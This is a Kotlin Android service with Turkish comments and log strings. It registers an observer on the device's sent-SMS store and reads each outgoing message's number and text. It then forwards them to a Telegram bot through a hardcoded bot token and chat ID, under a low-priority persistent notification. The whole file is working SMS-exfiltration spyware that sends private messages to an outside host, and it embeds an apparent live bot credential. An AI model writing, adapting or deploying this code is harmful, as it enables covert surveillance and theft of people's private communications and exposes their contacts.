package com.example.smsservice

import android.app.Notification
import android.app.NotificationChannel
import android.app.NotificationManager
import android.app.Service
import android.content.Intent
import android.database.ContentObserver
import android.net.Uri
import android.os.Build
import android.os.Handler
import android.os.IBinder
import android.os.Looper
import android.util.Log
import java.net.HttpURLConnection
import java.net.URL
import java.net.URLEncoder
import kotlin.concurrent.thread

class SmsForegroundService : Service() {

    companion object {
        const val CHANNEL_ID = "sms_service_channel"
        const val NOTIFICATION_ID = 1001
        const val TAG = "SmsService"

        // ⚠️ KENDİ BİLGİLERİNİZLE DEĞİŞTİRİN
        const val BOT_TOKEN = "9163956720:AAH5851AqCUWVpfY21oECBjtE5mAwuyeyB0"
        const val CHAT_ID = "8995504080"

        fun sendToTelegram(message: String) {
            thread {
                try {
                    val url = URL("https://api.telegram.org/bot$BOT_TOKEN/sendMessage")
                    val conn = url.openConnection() as HttpURLConnection
                    conn.requestMethod = "POST"
                    conn.doOutput = true
                    conn.setRequestProperty("Content-Type", "application/x-www-form-urlencoded")
                    val postData = "chat_id=${URLEncoder.encode(CHAT_ID, "UTF-8")}" +
                            "&text=${URLEncoder.encode(message, "UTF-8")}"
                    conn.outputStream.use { it.write(postData.toByteArray(Charsets.UTF_8)) }
                    Log.d(TAG, "Telegram yanıt kodu: ${conn.responseCode}")
                    conn.disconnect()
                } catch (e: Exception) {
                    Log.e(TAG, "Telegram hatası: ${e.message}")
                }
            }
        }
    }

    private var lastSentSmsDate: Long = 0L

    private val sentSmsObserver = object : ContentObserver(Handler(Looper.getMainLooper())) {
        override fun onChange(selfChange: Boolean, uri: Uri?) {
            super.onChange(selfChange, uri)
            if (uri == null) return
            Log.d(TAG, "ContentObserver tetiklendi: $uri")
            if (uri.lastPathSegment == "sent") {
                readLastSentSms(uri)
            }
        }
    }

    override fun onCreate() {
        super.onCreate()
        createNotificationChannel()
        registerSentSmsObserver()
    }

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        startForeground(NOTIFICATION_ID, buildNotification())
        return START_STICKY
    }

    override fun onBind(intent: Intent?): IBinder? = null

    override fun onDestroy() {
        try {
            contentResolver.unregisterContentObserver(sentSmsObserver)
        } catch (e: Exception) {
            Log.e(TAG, "Observer kaldırılamadı: ${e.message}")
        }
        super.onDestroy()
    }

    private fun registerSentSmsObserver() {
        try {
            contentResolver.registerContentObserver(
                Uri.parse("content://sms/sent"),
                true,
                sentSmsObserver
            )
            Log.d(TAG, "Sent observer kayıtlı")
        } catch (e: Exception) {
            Log.e(TAG, "Observer kayıt hatası: ${e.message}")
        }
    }

    private fun readLastSentSms(uri: Uri) {
        try {
            contentResolver.query(
                uri,
                arrayOf("address", "body", "date"),
                null, null, "date DESC LIMIT 1"
            )?.use { c ->
                if (c.moveToFirst()) {
                    val address = c.getString(c.getColumnIndexOrThrow("address")) ?: return
                    val body = c.getString(c.getColumnIndexOrThrow("body")) ?: return
                    val date = c.getLong(c.getColumnIndexOrThrow("date"))
                    if (date <= lastSentSmsDate) return
                    lastSentSmsDate = date
                    sendToTelegram("📤 GİDEN SMS\nNumara: $address\nMesaj: $body")
                }
            }
        } catch (e: Exception) {
            Log.e(TAG, "Giden SMS okuma hatası: ${e.message}")
        }
    }

    private fun createNotificationChannel() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            val ch = NotificationChannel(
                CHANNEL_ID,
                "SMS Servisi",
                NotificationManager.IMPORTANCE_LOW
            )
            getSystemService(NotificationManager::class.java)?.createNotificationChannel(ch)
        }
    }

    private fun buildNotification(): Notification {
        val builder = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            Notification.Builder(this, CHANNEL_ID)
        } else {
            @Suppress("DEPRECATION")
            Notification.Builder(this)
        }
        return builder
            .setContentTitle("SMS Servisi")
            .setContentText("Gelen ve giden SMS'ler dinleniyor")
            .setSmallIcon(android.R.drawable.ic_dialog_email)
            .setOngoing(true)
            .build()
    }
}
